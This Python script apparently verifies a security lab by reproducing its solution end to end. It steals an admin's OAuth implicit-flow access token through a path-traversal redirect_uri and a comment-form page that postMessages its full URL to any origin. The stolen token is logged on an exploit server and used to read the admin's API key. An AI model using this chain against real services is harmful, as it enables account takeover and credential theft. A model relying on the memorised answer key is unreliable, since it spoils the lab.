#!/usr/bin/env python3
"""
Verify: Stealing OAuth access tokens via a proxy page.

Mirrors the official solution:
  1. Implicit flow — the token arrives at /oauth-callback#access_token=….
  2. redirect_uri is validated by prefix only, with no path normalization →
     /oauth-callback/../post/comment/comment-form passes (directory traversal).
  3. The comment form (iframe page) postMessages window.location.href —
     INCLUDING the fragment — to its parent with targetOrigin '*'.
  4. The attacker hosts an iframe of /auth with the traversal redirect_uri;
     the victim's token lands in the comment-form page's fragment inside the
     attacker's page, and the postMessage hands the full href to the
     attacker's listener script, which logs it.
  5. GET /me with the stolen Bearer token → the admin's API key → submit.

(The postMessage hop is simulated here in pure HTTP: "the browser runs the
 comment-form script" = POST the full href (fragment included) to the
 exploit server, exactly what the listener's fetch() does.)
"""
import http.cookiejar
import json
import re
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:4500"
BLOG = "blog.lvh.me:4500"
SOCIAL = "social.lvh.me:4500"
EXPLOIT = "exploit.lvh.me:4500"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Browser:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), _NoRedirect())

    def _send(self, host, path, data=None, headers=None):
        req = urllib.request.Request(f"{BASE}{path}", data=data)
        req.add_header("Host", host)
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        try:
            resp = self.opener.open(req, timeout=8)
            return resp.status, resp.headers.get("Location"), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, (e.headers.get("Location") if e.headers else None), \
                e.read().decode("utf-8", "replace")

    def get(self, host, path, headers=None):
        return self._send(host, path, headers=headers)

    def post(self, host, path, fields):
        return self._send(host, path,
                         urllib.parse.urlencode(fields).encode())


def main():
    attacker = Browser()

    # 1) implicit flow: token lands at /oauth-callback#access_token=…
    attacker.post(SOCIAL, "/social-login-do", {"username": "wiener", "password": "peter"})
    st, loc, body = attacker.get(SOCIAL, "/auth?" + urllib.parse.urlencode({
        "client_id": "lab-blog-client",
        "redirect_uri": f"http://{BLOG}/oauth-callback",
        "response_type": "token", "scope": "openid profile email", "nonce": "1"}))
    frag = urllib.parse.urlparse(loc or "").fragment
    print(f"[1] /auth (implicit) -> {st}; fragment: {frag[:50]}…")

    # 2) traversal redirect passes the flawed whitelist
    st_ext, _, _ = attacker.get(SOCIAL, "/auth?" + urllib.parse.urlencode({
        "client_id": "lab-blog-client", "redirect_uri": f"http://{EXPLOIT}/exploit",
        "response_type": "token", "scope": "openid profile email"}))
    print(f"[2a] external redirect_uri -> {st_ext} (blocked = {st_ext == 400})")
    st_trav, loc_trav, body_trav = attacker.get(SOCIAL, "/auth?" + urllib.parse.urlencode({
        "client_id": "lab-blog-client",
        "redirect_uri": f"http://{BLOG}/oauth-callback/../post/comment/comment-form",
        "response_type": "token", "scope": "openid profile email", "nonce": "-1552239120"}))
    print(f"[2b] traversal to comment-form -> {st_trav}; Location: {(loc_trav or '')[:100]}")
    traversal_ok = "/post/comment/comment-form" in (loc_trav or "")

    # 3) the comment form is a proxy page: it postMessages the full href
    #    (fragment included) to ANY parent origin ('*')
    st_cf, _, cf = attacker.get(BLOG, "/post/comment/comment-form")
    proxy_ok = ("postMessage" in cf and "'*'" in cf and "window.location.href" in cf)
    print(f"[3] comment-form postMessages href to '*' -> postMessage={proxy_ok}")

    # 4) the victim (admin) loads the exploit page in a "browser":
    #    iframe /auth → comment-form#token → script → parent (exploit) → log
    victim = Browser()
    victim.post(SOCIAL, "/social-login-do", {"username": "admin", "password": "adminpass"})
    # the iframe request (with the traversal redirect_uri)
    st, loc, body = victim.get(SOCIAL, "/auth?" + urllib.parse.urlencode({
        "client_id": "lab-blog-client",
        "redirect_uri": f"http://{BLOG}/oauth-callback/../post/comment/comment-form",
        "response_type": "token", "scope": "openid profile email", "nonce": "-1552239120"}))
    frag = urllib.parse.urlparse(loc or "").fragment
    token = (re.search(r"access_token=([0-9a-f]+)", frag) or [None, None])[1] \
        if frag else None
    print(f"[4] victim iframe -> comment-form fragment: access_token={token}")
    # the comment-form script runs: postMessage(href) to parent (the exploit page);
    # the exploit listener does fetch('/' + encodeURIComponent(e.data.data))
    href = loc or ""
    victim.get(EXPLOIT, "/" + urllib.parse.quote(href, safe=""))
    st, _, logbody = attacker.get(EXPLOIT, "/log")
    print(f"    exploit log captured href: "
          f"{'comment-form' in logbody and 'access_token' in logbody}")

    # 5) use the stolen token → admin API key → submit
    st, _, body = attacker.get(SOCIAL, "/me",
                               headers={"Authorization": f"Bearer {token}"})
    data = json.loads(body)
    apikey = data.get("apikey")
    print(f"[5] GET /me (Bearer stolen) -> {st}; apikey = {apikey}")
    st, _, body = attacker.post(BLOG, "/submit-solution", {"answer": apikey})
    solved = "Congratulations" in body
    print(f"[6] submit apikey -> {st}: solved = {solved}")

    print("\nRESULT:", "SOLVED" if (traversal_ok and proxy_ok and token
                                    and apikey and solved) else "RETRY")


if __name__ == "__main__":
    main()